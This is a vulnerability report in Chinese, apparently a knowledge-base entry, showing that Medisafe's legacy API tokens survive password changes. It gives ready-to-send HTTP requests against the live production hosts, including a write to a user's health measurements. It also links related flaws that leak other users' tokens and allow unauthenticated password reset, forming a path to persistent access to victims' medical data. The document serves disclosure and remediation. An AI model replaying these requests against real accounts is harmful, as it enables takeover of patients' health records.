# Medisafe legacy authtoken 口令变更/重置后仍有效（会话未吊销）

产品：Medisafe 生产同步服务
- legacy 读/写面：`https://sync.medisafeproject.com/api/1.0/*`（身份 = query 参数 `authtoken`）
- v3 登录面：`https://api.medisafeproject.com/api/v3/auth/login`（口令登录，签发 accessToken）
- 归类：broken-authentication / session-management
- 性质：设计缺陷，无 CVE

## 一句话结论
legacy API 的 `authtoken` 是一张在口令修改/重置后**不会失效**的长期身份凭证；改密无法把已拿到 token 的攻击者踢下线，且该 token 同时是 legacy 写通道的唯一身份凭证。

## 前置条件
1. 目标 Medisafe 生产账号的一条 legacy `authtoken`（UUID 形式）。获取途径：
   - 自控账号登录后从 `GET /api/v3/user/{self}` 的 `UserDto.authToken` 读取；
   - 或经 medfriend connect 拿到他人 `authToken`（见相关条目 KB 853）。
2. 该账号的登录口令此后被用户修改或重置过（用于证明「改密 ≠ 吊销」）。
3. 能直连 `sync.medisafeproject.com` 与 `api.medisafeproject.com`；本机有 TUN/fake-IP/全局代理时
   `requests` 设 `trust_env=False`，`curl` 加 `--noproxy '*'`。

## 复现步骤（四发定标）

### ① 阳性：旧 authtoken 仍被接受
```http
GET /api/1.0/user/settings?authtoken=<LEGACY_AUTHTOKEN> HTTP/1.1
Host: sync.medisafeproject.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130
Accept: */*
```
期望：
```
HTTP/1.1 200
{"settings":null,"resultCode":1}
```

### ② 阴性对照：无效 token 也回 200，只能看 body
```http
GET /api/1.0/user/settings?authtoken=5315c006-d01e-4048-bfbc-d8592be785ab HTTP/1.1
Host: sync.medisafeproject.com
```
期望：
```
HTTP/1.1 200
{"resultCode":0,"resultMessage":"user not authorize","humanReadableDescription":"Bad Request"}
```
👉 判据是 `resultCode` / `resultMessage`，**不是 HTTP 状态码**（本接口恒 200）。

### ③ 证明口令确实已变：旧口令登录 v3 必须失败
```http
POST /api/v3/auth/login HTTP/1.1
Host: api.medisafeproject.com
Content-Type: application/json
Content-Encoding: gzip
Installation-Id: <任意 UUID>

(gzip){"account":"<EMAIL>","password":"<OLD_PASSWORD>","installation":{...},"loginToken":""}
```
期望：
```
HTTP/1.1 401
{"error":"Wrong credentials"}
```
若仍 200 说明口令没变，无法证明「未吊销」，先完成改密再重试。

### ④ 证明该 token 不是只读残留：走 legacy 写通道
```http
POST /api/1.0/measurement/update?authtoken=<LEGACY_AUTHTOKEN> HTTP/1.1
Host: sync.medisafeproject.com
Content-Type: application/json

{"id":"<uuid>","type":"WEIGHT","timestamp":1794012871827,"value":77.7}
```
期望：
```
HTTP/1.1 200
{"resultCode":1}
```
随后 `GET https://api.medisafeproject.com/api/v3/user/{self}/measurement`（带自己的 v3 accessToken）
应能读回刚写入的行 → 证明旧 authtoken 是 legacy 侧完整的身份凭证，可读（user/settings）也可写（measurement/update|delete）。

## 判定标准
- ① `resultCode=1` 且 ③ 为 401 → **成立**：服务端未做「口令变更即吊销会话」。
- ② 必须做：不要拿 HTTP 200 当认证成功的证据，否则会把任何 token 都判成有效（假阳性）。
- ④ 必须做（或至少做一条写操作）：区分「只读残留接口没做校验」与「整条 legacy 身份链未吊销」。

## 常见失败原因
- 拿 200 直接判成功：本 API 无效 token 也回 200，必须解析 `resultCode`。
- 改密后拿**新** token 测：新 token 有效是正常的，要测的是改密**前**签发的旧 token。
- 改密与复测之间账号重新登录过、客户端刷新过 token：需用改密前抓到的旧值。
- 请求头/路径写成 `/api/v3/user/settings`：legacy 面是 `/api/1.0/`，两套体系不通用。
- 走代理时被拦截页污染：curl 加 `--noproxy '*'`，requests `trust_env=False`。

## 影响链
1. 通过 medfriend connect 等途径取得受害者 `authToken`（KB 853：任意自控账号 connect 他人邀请码，响应 `UserDto` 直接回显邀请人 authToken）。
2. 受害者发现异常后修改/重置口令 —— 旧 authToken 依然有效。
3. 攻击者持旧 token 持续读 `user/settings`、写 `measurement/update|delete`，形成长期持久化访问。

## 修复建议
口令修改/重置时，服务端应吊销或轮换该用户所有已签发 token（含 legacy `authtoken`）；legacy 面应改为可撤销的服务端会话（带版本号/吊销表），而非长期静态 UUID。

## 相关条目
- KB 830：legacy `/api/1.0/user/password/reset` 无鉴权（改密入口）。
- KB 853：medfriend 邀请码可猜测 → connect 回显他人 authToken（token 来源）。
- KB 827（negative）：legacy `/api/1.0/medfriend/*` 未部署，别在 legacy 面找关系接口。